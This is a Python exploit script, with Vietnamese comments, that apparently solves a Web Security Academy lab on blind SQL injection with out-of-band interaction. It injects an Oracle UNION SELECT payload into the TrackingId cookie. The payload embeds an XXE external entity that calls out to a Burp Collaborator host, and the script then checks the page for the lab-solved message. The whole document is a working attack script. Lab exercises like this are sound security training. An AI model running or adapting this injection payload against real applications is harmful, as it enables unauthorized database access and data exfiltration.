# python sql_injection_solution_16.py -t https://0a6f00c603ed770680e21c25000900a2.web-security-academy.net/ -b 7v3r9jrall9yl4egg4zluniff6lx9xxm.oastify.com --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, burp_collaborator, proxy=None):
        self.url = target_url.rstrip('/')
        self.burp_collaborator = burp_collaborator
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url)

        # httpx: cookies là httpx.Cookies
        self.original_tracking_id = self.session.cookies.get('TrackingId')
        self.original_session = self.session.cookies.get('session')
        
        # httpx không có list_domains() → dùng domain từ URL
        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG domain: {self.domain}")

    def send_payload(self):
        url = self.url + "/"
        
        # query = f"""' || (SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://{self.burp_collaborator}/"> %remote;]>'),'/l') FROM dual) --"""
        query = f"""' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://{self.burp_collaborator}/"> %remote;]>'),'/l') FROM dual --"""

        payload = f"{self.original_tracking_id}{query}"
        print(f"[!] DEBUG: {payload}")
        
        # URL-encode
        payload_encode_url = urllib.parse.quote_plus(payload)
        print(f"[!] DEBUG: {payload_encode_url}")
        
        # Set cookie trong httpx
        self.session.cookies.set('TrackingId', payload_encode_url, domain=self.domain)
        self.session.cookies.set('session', self.original_session, domain=self.domain)

        res = self.session.get(url)
        print(f"[!] DEBUG HTTP version: {res.http_version}")
        match = re.findall(r"Congratulations, you solved the lab!", res.text)
        return match[0]


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with out-of-band interaction")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-b", "--burp-collaborator", required=True, help="Burp Collaborator URL (e.g. xxx.oastify.com)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.burp_collaborator, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")
    results = exploit_bot.send_payload()
    print(f"[*] {results}")

if __name__ == "__main__":
    main()